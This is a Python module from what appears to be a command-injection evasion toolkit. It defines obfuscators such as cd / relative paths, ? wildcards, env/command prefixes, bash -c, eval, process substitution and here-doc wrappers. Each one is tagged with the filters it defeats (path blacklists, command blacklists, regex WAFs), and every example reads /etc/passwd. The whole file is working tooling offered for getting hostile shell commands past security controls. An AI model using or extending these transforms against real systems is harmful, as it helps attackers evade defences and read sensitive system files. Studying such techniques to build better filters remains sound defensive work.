"""Category H — path and execution-mode wrappers."""

from __future__ import annotations

import shlex

from .base import ObfuscationError, Obfuscator
from .helpers import (
    ALL_SHELLS,
    BASH_BUILTINS,
    BASH_ZSH,
    SAFE_WORD_RE,
    STATEFUL_BUILTINS,
    STRICT_WORD_RE,
    ensure_no_heredoc,
    find_first_command,
    lex_shell,
    modify_first_command_word,
    prefix_first_command_word,
    require_nonempty,
    tokens_to_text,
)

CATEGORY = "路径与执行方式类"


class CdRootRelative(Obfuscator):
    id = "cd_root_relative"
    name = "cd / 后使用相对路径"
    category = CATEGORY
    description = "在子 Shell 中先 cd /，再把所有裸绝对路径参数开头的 / 去掉。"
    principle = "以根目录为当前目录，etc/passwd 与 /etc/passwd 指向同一文件；完整绝对路径不再出现在载荷中。"
    example = "(cd /;cat etc/passwd)"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "ampersand_filtered",
        "path_blacklist",
        "regex_waf",
    ]
    requires = []
    risk_note = "输出仍含 cd / 的分隔符；只支持无引号、无重定向、无管道的简单命令。相对参数含义会随 cwd 改变；/dev/tcp、/dev/udp 不适用。有状态内建命令不适用。"
    avoid_when = ["semicolon_filtered", "space_filtered"]
    recommend_ranks = {"path_blacklist": 7}

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        ensure_no_heredoc(command)
        tokens = lex_shell(command)
        words = [token for token in tokens if token.kind == "word"]
        if not words:
            raise ObfuscationError("命令为空或无法识别简单命令。")
        if any(token.kind == "op" for token in tokens):
            raise ObfuscationError("cd / 相对路径技术只支持无运算符、无重定向的简单命令。")
        if any(not SAFE_WORD_RE.fullmatch(token.text) for token in words):
            raise ObfuscationError("cd / 相对路径技术要求命令词和参数都是裸词（不含引号、变量、通配符）。")
        first = words[0].text.rsplit("/", 1)[-1]
        if first in STATEFUL_BUILTINS:
            raise ObfuscationError("首个命令是有状态内建命令，放入子 Shell 后不等价。")
        if any(word.text.startswith(("/dev/tcp/", "/dev/udp/")) for word in words):
            raise ObfuscationError("/dev/tcp 与 /dev/udp 是 Bash 特殊路径，不能去掉开头的 /。")
        changed = False
        for word in words:
            if word.text.startswith("/"):
                word.text = word.text.lstrip("/")
                changed = True
        if not changed:
            raise ObfuscationError("命令中没有以 / 开头的裸绝对路径。")
        return "(cd /;" + tokens_to_text(tokens) + ")"


class CdSplitPath(Obfuscator):
    id = "cd_split_path"
    name = "cd 到目录后拆分路径"
    category = CATEGORY
    description = "把 `cat /etc/passwd` 变成子 Shell 中的 `cd /etc;cat passwd`。"
    principle = "把绝对路径拆成 cd 目标与相对文件名，避免连续路径签名。"
    example = "(cd /etc;cat passwd)"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "ampersand_filtered",
        "path_blacklist",
        "regex_waf",
    ]
    requires = []
    risk_note = "只支持恰好两个裸词的简单命令，且第二词为绝对路径，如 cat /etc/passwd。使用分号、空格并改变工作目录（外层用子 Shell 隔离）。"
    avoid_when = ["semicolon_filtered", "space_filtered", "slash_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        ensure_no_heredoc(command)
        tokens = lex_shell(command)
        words = [token for token in tokens if token.kind == "word"]
        if len(words) != 2 or any(token.kind == "op" for token in tokens):
            raise ObfuscationError("cd 拆分路径技术要求恰好两个裸词，例如 cat /etc/passwd。")
        cmd, path = words[0].text, words[1].text
        if not SAFE_WORD_RE.fullmatch(cmd) or not SAFE_WORD_RE.fullmatch(path):
            raise ObfuscationError("命令和路径必须是裸词。")
        if not path.startswith("/") or path.startswith(("/dev/tcp/", "/dev/udp/")):
            raise ObfuscationError("第二个词必须是以 / 开头的普通绝对路径。")
        first = cmd.rsplit("/", 1)[-1]
        if first in STATEFUL_BUILTINS:
            raise ObfuscationError("有状态内建命令放入子 Shell 后不等价。")
        directory, _, basename = path.rpartition("/")
        directory = directory or "/"
        if not basename:
            raise ObfuscationError("路径必须以文件名结尾。")
        return f"(cd {directory};{cmd} {basename})"


class PathBasename(Obfuscator):
    id = "path_basename"
    name = "绝对路径命令改用 PATH 查找"
    category = CATEGORY
    description = "把绝对命令路径 /usr/bin/cat 改成裸命令名 cat，交给 PATH 查找。"
    principle = "去掉绝对目录后，依赖目标 PATH 找到同一可执行文件，绕过按路径签名的规则。"
    example = "cat /etc/passwd"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "ampersand_filtered",
        "command_blacklist",
        "path_blacklist",
        "regex_waf",
    ]
    requires = []
    risk_note = "仅当 /usr/bin/cat 这类绝对路径的命令 basename 在 PATH 中解析到同一程序时等价；可能被同名函数/别名或不同版本劫持。对裸命令名无操作。"
    avoid_when = ["dollar_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)

        def transform(word: str) -> str:
            if not word.startswith("/") or word.startswith(("/dev/tcp/", "/dev/udp/")):
                raise ObfuscationError("该技术要求首个命令词是绝对可执行文件路径（如 /usr/bin/cat）。")
            basename = word.rstrip("/").rsplit("/", 1)[-1]
            if not basename:
                raise ObfuscationError("绝对命令路径缺少文件名。")
            return basename

        return modify_first_command_word(command, transform)


class AbsPathWildcard(Obfuscator):
    id = "abs_path_wildcard"
    name = "绝对命令路径 ? 拆分"
    category = CATEGORY
    description = "对绝对命令路径的 basename 做 ? 单字符通配，如 /usr/bin/cat → /usr/bin/c?t。"
    principle = "Shell 在执行前展开命令路径中的通配符，得到同一个可执行文件。"
    example = "/usr/bin/c?t /etc/passwd"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "ampersand_filtered",
        "command_blacklist",
        "path_blacklist",
        "regex_waf",
    ]
    requires = []
    risk_note = "需要目标上该通配模式只匹配预期文件；命令路径不是裸词或没有绝对路径时不适用。"
    avoid_when = ["digits_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)

        def transform(word: str) -> str:
            if not word.startswith("/") or word.startswith(("/dev/tcp/", "/dev/udp/")):
                raise ObfuscationError("该技术要求首个命令词是绝对可执行文件路径（如 /usr/bin/cat）。")
            basename = word.rstrip("/").rsplit("/", 1)[-1]
            if len(basename) < 2 or not SAFE_WORD_RE.fullmatch(word):
                raise ObfuscationError("命令 basename 太短或含特殊字符，无法使用 ? 通配。")
            replacement = basename[:-2] + "?" + basename[-1]
            slash = word.rfind("/")
            return word[: slash + 1] + replacement

        return modify_first_command_word(command, transform)


class CommandPrefix(Obfuscator):
    id = "command_prefix"
    name = "command 前缀"
    category = CATEGORY
    description = "在首个命令词前插入 command，忽略同名函数/别名，直接按内建查找规则执行。"
    principle = "command 是 POSIX 特殊内建，跳过函数查找并正常搜索 PATH/内建。"
    example = "command cat /etc/passwd"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "pipe_filtered",
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "backslash_filtered",
        "dollar_filtered",
        "brace_filtered",
        "dot_filtered",
        "digits_filtered",
        "uppercase_filtered",
        "command_blacklist",
        "regex_waf",
    ]
    requires = []
    risk_note = "不会隐藏命令名文本；若目标是 alias 或函数黑名单，它可改变命中的解析路径。输出仍含空格。"
    avoid_when = ["space_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        return prefix_first_command_word(command, "command ")


class BuiltinPrefix(Obfuscator):
    id = "builtin_prefix"
    name = "builtin 前缀"
    category = CATEGORY
    description = "对 Bash/Zsh 内建命令加 builtin 前缀，强制走内建实现。"
    principle = "builtin 只执行 Shell 内建，不受同名外部程序/函数影响。"
    example = "builtin echo hello"
    shell_compatibility = BASH_ZSH
    applicable_when = [
        "pipe_filtered",
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "backslash_filtered",
        "dollar_filtered",
        "brace_filtered",
        "dot_filtered",
        "digits_filtered",
        "uppercase_filtered",
        "command_blacklist",
        "regex_waf",
    ]
    requires = []
    risk_note = "仅适用于 Bash/Zsh 内建命令（如 echo、printf、cd、read）；dash/sh 没有 builtin。对 cat 等外部命令会失败。"
    avoid_when = ["space_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        _, _, word = find_first_command(command)
        if word not in BASH_BUILTINS:
            raise ObfuscationError(f"{word!r} 不是可作为 builtin 前缀的 Bash 内建命令。")
        return prefix_first_command_word(command, "builtin ")


class EnvPrefix(Obfuscator):
    id = "env_prefix"
    name = "env 执行"
    category = CATEGORY
    description = "在外部命令前插入 env，由 /usr/bin/env 查找并执行目标程序。"
    principle = "env 作为独立进程设置运行环境并 exec 目标，改变执行链，绕过 shell 层命令过滤/别名。"
    example = "env cat /etc/passwd"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "pipe_filtered",
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "backslash_filtered",
        "dollar_filtered",
        "brace_filtered",
        "dot_filtered",
        "digits_filtered",
        "uppercase_filtered",
        "command_blacklist",
        "regex_waf",
    ]
    requires = ["env"]
    risk_note = "依赖目标有 env；只适用于外部命令，不适用于 echo/printf/cd 等内建，且不会隐藏命令名。"
    avoid_when = ["space_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        _, _, word = find_first_command(command)
        base = word.rsplit("/", 1)[-1]
        if base in BASH_BUILTINS or not STRICT_WORD_RE.fullmatch(word):
            raise ObfuscationError("env 只适用于外部命令的裸命令词；Shell 内建命令不保证等价。")
        return prefix_first_command_word(command, "env ")


class BashCWrap(Obfuscator):
    id = "bash_c_wrap"
    name = "bash -c 包裹"
    category = CATEGORY
    description = "把整条命令放入 bash -c 的脚本字符串中。"
    principle = "外层 Shell 只负责启动 bash 并传递一个字符串，命令在子 Bash 中解析；过滤规则看到的是一层引号包裹的文本。"
    example = "bash -c 'cat /etc/passwd'"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "pipe_filtered",
        "ampersand_filtered",
        "double_quote_filtered",
        "backslash_filtered",
        "dollar_filtered",
        "brace_filtered",
        "dot_filtered",
        "digits_filtered",
        "uppercase_filtered",
        "command_blacklist",
        "regex_waf",
    ]
    requires = ["bash"]
    risk_note = "外层语法是 POSIX，但运行需要目标有 bash；子 Shell 不继承未导出的变量/函数/别名。仍含单引号。"
    avoid_when = ["single_quote_filtered", "quotes_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        return f"bash -c {shlex.quote(command)}"


class ShCWrap(Obfuscator):
    id = "sh_c_wrap"
    name = "sh -c 包裹"
    category = CATEGORY
    description = "把整条命令放入 sh -c 的脚本字符串中。"
    principle = "POSIX sh 常见的字符串执行方式，兼容性比 bash -c 更广。"
    example = "sh -c 'cat /etc/passwd'"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "pipe_filtered",
        "ampersand_filtered",
        "double_quote_filtered",
        "backslash_filtered",
        "dollar_filtered",
        "brace_filtered",
        "dot_filtered",
        "digits_filtered",
        "uppercase_filtered",
        "command_blacklist",
        "regex_waf",
    ]
    requires = ["sh"]
    risk_note = "需要 sh；若目标是精简环境，sh 行为/内建可能与当前 Shell 不同。仍含单引号。"
    avoid_when = ["single_quote_filtered", "quotes_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        return f"sh -c {shlex.quote(command)}"


class EvalWrap(Obfuscator):
    id = "eval_wrap"
    name = "eval 二次解析"
    category = CATEGORY
    description = "把命令作为单引号字符串交给 eval 再次解析执行。"
    principle = "eval 先把参数拼接为一个命令再解析，形成第二层解析；只需当前 Shell。"
    example = "eval 'cat /etc/passwd'"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "pipe_filtered",
        "ampersand_filtered",
        "double_quote_filtered",
        "backslash_filtered",
        "dollar_filtered",
        "brace_filtered",
        "dot_filtered",
        "digits_filtered",
        "uppercase_filtered",
        "command_blacklist",
        "regex_waf",
    ]
    requires = []
    risk_note = "仅在当前 Shell 中执行；命令中的引号经 shlex.quote 转义。仍含单引号，且不隐藏命令名文本。"
    avoid_when = ["single_quote_filtered", "quotes_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        return f"eval {shlex.quote(command)}"


class SourceProcessSub(Obfuscator):
    id = "source_process_sub"
    name = "source 进程替换"
    category = CATEGORY
    description = "通过进程替换把 printf 生成的脚本收进当前 Shell 执行：. <(printf ...)。"
    principle = "进程替换提供一个临时文件描述符，点命令在当前 Shell 中 source 它。"
    example = ". <(printf '%s\\n' 'cat /etc/passwd')"
    shell_compatibility = BASH_ZSH
    applicable_when = [
        "ampersand_filtered",
        "double_quote_filtered",
        "brace_filtered",
        "digits_filtered",
        "uppercase_filtered",
        "command_blacklist",
        "regex_waf",
    ]
    requires = ["printf"]
    risk_note = "依赖 Bash/Zsh 的进程替换；在当前 Shell 中执行，命令里的 exit 会退出当前 Shell，变量修改会保留。"
    avoid_when = ["single_quote_filtered", "quotes_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        return f". <(printf '%s\\n' {shlex.quote(command)})"


class BashProcessSub(Obfuscator):
    id = "bash_process_sub"
    name = "bash 进程替换"
    category = CATEGORY
    description = "用进程替换把脚本内容喂给新的 bash：bash <(printf ...)。"
    principle = "<( ) 生成可读文件描述符，bash 将其作为脚本文件执行，形成一层额外解析。"
    example = "bash <(printf '%s\\n' 'cat /etc/passwd')"
    shell_compatibility = BASH_ZSH
    applicable_when = [
        "ampersand_filtered",
        "double_quote_filtered",
        "brace_filtered",
        "digits_filtered",
        "uppercase_filtered",
        "command_blacklist",
        "regex_waf",
    ]
    requires = ["bash", "printf"]
    risk_note = "需要外层 Bash/Zsh 的进程替换和目标端的 bash；子 Bash 不继承未导出变量。"
    avoid_when = ["single_quote_filtered", "quotes_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        return f"bash <(printf '%s\\n' {shlex.quote(command)})"


class HereStringBash(Obfuscator):
    id = "here_string_bash"
    name = "bash here-string"
    category = CATEGORY
    description = "把命令作为 here-string 交给新的 bash：bash<<<'...'。"
    principle = "<<<word 将 word 加换行后作为标准输入，bash 从标准输入读取并执行脚本。"
    example = "bash<<<'cat /etc/passwd'"
    shell_compatibility = BASH_ZSH
    applicable_when = [
        "ampersand_filtered",
        "double_quote_filtered",
        "brace_filtered",
        "digits_filtered",
        "uppercase_filtered",
        "command_blacklist",
        "regex_waf",
    ]
    requires = ["bash"]
    risk_note = "外层 here-string 需要 Bash/Zsh，另需目标上的 bash；脚本的标准输入被 here-string 占用，读取 stdin 的命令可能得到 EOF。"
    avoid_when = ["single_quote_filtered", "quotes_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        return f"bash<<<{shlex.quote(command)}"


class HeredocBash(Obfuscator):
    id = "heredoc_bash"
    name = "bash here-doc"
    category = CATEGORY
    description = "用 here-doc 把多行脚本喂给 bash，分隔符用反斜杠转义以避免展开。"
    principle = "<<\\EOF 提供无需引号的 here-doc，内容在 bash 子进程中按脚本执行。"
    example = "bash<<\\__EVASIV_EOF__\ncat /etc/passwd\n__EVASIV_EOF__"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "ampersand_filtered",
        "double_quote_filtered",
        "brace_filtered",
        "digits_filtered",
        "uppercase_filtered",
        "command_blacklist",
        "regex_waf",
    ]
    requires = ["bash"]
    risk_note = "使用真实换行与反斜杠；外层语法是 POSIX，但需目标上的 bash。被执行的脚本若读取 stdin 会读到 here-doc 剩余数据/EOF。"
    avoid_when = ["newline_filtered", "backslash_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        delimiter = "__EVASIV_EOF__"
        lines = command.splitlines()
        while delimiter in lines:
            delimiter += "_"
        body = command if command.endswith("\n") else command + "\n"
        return f"bash<<\\{delimiter}\n{body}{delimiter}"
